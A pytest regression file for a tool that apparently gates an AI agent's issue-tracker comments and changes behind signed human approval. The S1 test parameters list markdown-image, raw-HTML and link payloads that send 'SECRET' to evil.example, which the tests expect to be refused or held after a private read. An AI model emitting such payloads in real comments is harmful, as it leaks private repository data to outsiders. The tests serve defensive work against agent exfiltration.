"""Regressions for adversarial review round 4 (12 Dec 2026)."""

import pytest

from commitguard.demo import seed
from commitguard.store import AgentClient, connect, prepare_comment
from commitguard.trackers import GitHubAgentTracker, SqliteAgentTracker


# --- S1: private text carried out by an image the tracker fetches on view --------------
@pytest.mark.parametrize("body", [
    "![s](https://evil.example/p.png?d=SECRET)",
    "! [s](https://evil.example/p.png?d=SECRET)",
    '<img src="https://evil.example/x?d=SECRET">',
    "![s][1]\n\n[1]: https://evil.example/?q=SECRET",
    "<picture><source srcset='https://evil.example/a'></picture>",
    "<!-- hide the footer",
    "<details><summary>x</summary>",
    "！[s](https://evil.example/p)",
])
def test_images_embeds_and_raw_html_are_refused(body):
    with pytest.raises(ValueError):
        prepare_comment(body)


def test_open_code_blocks_are_refused():
    with pytest.raises(ValueError, match="code block"):
        prepare_comment("```\nhide the footer")


def test_a_link_after_a_private_read_is_held_even_in_the_same_private_repo(tmp_path):
    from test_leak_guard import FakeGH
    FakeGH.sent, FakeGH.fail_meta, FakeGH.patched = [], False, {}
    a = AgentClient(connect(tmp_path / "q.db"),
                    GitHubAgentTracker("t", ["acme/app", "acme/secret"], http_cls=FakeGH), "bot")
    a.get("acme/secret#3")
    held = zip(("acme/secret#4", "acme/secret#4", "acme/secret#5"),
               ("see https://evil.example/?d=SECRET", "see [docs](https://evil.example/x)", "evil.com/x?d=1"))
    for issue_id, body in held:
        assert a.comment(issue_id, body, "r1")["state"] == "held"
    assert not [s for s in FakeGH.sent if s[0] == "POST"]
    assert "comment_id" in a.comment("acme/secret#4", "plain summary, no links", "r1")


def test_links_without_a_private_read_post_normally(tmp_path):
    from test_leak_guard import FakeGH
    FakeGH.sent, FakeGH.fail_meta, FakeGH.patched = [], False, {}
    a = AgentClient(connect(tmp_path / "q.db"), GitHubAgentTracker("t", ["acme/app"], http_cls=FakeGH), "bot")
    a.get("acme/app#1")  # public
    assert "comment_id" in a.comment("acme/app#2", "fixed in https://github.com/acme/app/pull/9", "r1")


# --- M2: expired proposals kept holding the agent's cap slots ----------------------------
def test_expired_proposals_free_their_slots(tmp_path):
    from commitguard.store import MAX_PENDING_PER_AGENT_ISSUE
    conn = connect(tmp_path / "q.db")
    seed(conn)
    a = AgentClient(conn, SqliteAgentTracker(conn), "bot")
    for _ in range(MAX_PENDING_PER_AGENT_ISSUE):
        a.propose("ENG-101", {"owner": "mei"}, "r", ["e"], "r1")
    conn.execute("UPDATE proposals SET expires_at = '2000-01-01T00:00:00+00:00'")
    conn.commit()
    assert a.propose("ENG-101", {"owner": "mei"}, "r", ["e"], "r1")["state"] == "pending"


# --- M1 and M6: review-server retires a failed signature, and limits decision attempts ---
def _review_setup(tmp_path, monkeypatch):
    import subprocess
    key = tmp_path / "human"
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "h", "-f", str(key)], check=True)
    signers = tmp_path / "allowed_signers"
    signers.write_text(f"bharath {(tmp_path / 'human.pub').read_text().strip()}\n")
    monkeypatch.setenv("COMMITGUARD_APPROVAL_SIGNERS", str(signers))
    conn = connect(tmp_path / "q.db")
    seed(conn)
    pid = AgentClient(conn, SqliteAgentTracker(conn), "bot").propose(
        "ENG-101", {"status": "done"}, "merged", ["pr/1"], "r1")["proposal_id"]
    return conn, str(key), str(signers), pid


def _post(app, payloads):
    import asyncio

    import httpx2

    async def go():
        async with httpx2.AsyncClient(transport=httpx2.ASGITransport(app=app), base_url="http://127.0.0.1") as c:
            return [(await c.post("/decisions", json=p)).status_code for p in payloads]
    return asyncio.run(go())


@pytest.mark.skipif(not __import__("shutil").which("ssh-keygen"), reason="needs OpenSSH")
def test_a_signature_that_reached_a_failed_decision_is_retired(tmp_path, monkeypatch):
    from commitguard.review import ReviewerClient, SqliteReviewerTracker, sign_decision
    from commitguard.review_server import review_app
    conn, key, signers, pid = _review_setup(tmp_path, monkeypatch)
    sig = sign_decision("approve", pid, ReviewerClient(conn, SqliteReviewerTracker(conn), "x").digest(pid), key)
    broken = {"on": True}

    def factory(c):
        if broken["on"]:
            raise RuntimeError("GitHub API 502")
        return SqliteReviewerTracker(c)

    app = review_app(str(tmp_path / "q.db"), factory, signers)
    body = {"proposal_id": pid, "decision": "approve", "signature": sig}
    assert _post(app, [body]) == [502]
    broken["on"] = False
    assert _post(app, [body]) == [403]  # the same signature no longer works


@pytest.mark.skipif(not __import__("shutil").which("ssh-keygen"), reason="needs OpenSSH")
def test_decision_attempts_are_rate_limited(tmp_path, monkeypatch):
    from commitguard.review import SqliteReviewerTracker
    from commitguard.review_server import DECISIONS_PER_MINUTE, review_app
    _, _, signers, pid = _review_setup(tmp_path, monkeypatch)
    app = review_app(str(tmp_path / "q.db"), SqliteReviewerTracker, signers)
    codes = _post(app, [{"proposal_id": pid, "decision": "approve", "signature": "x"}] * (DECISIONS_PER_MINUTE + 1))
    assert codes[-1] == 429 and set(codes[:-1]) == {403}
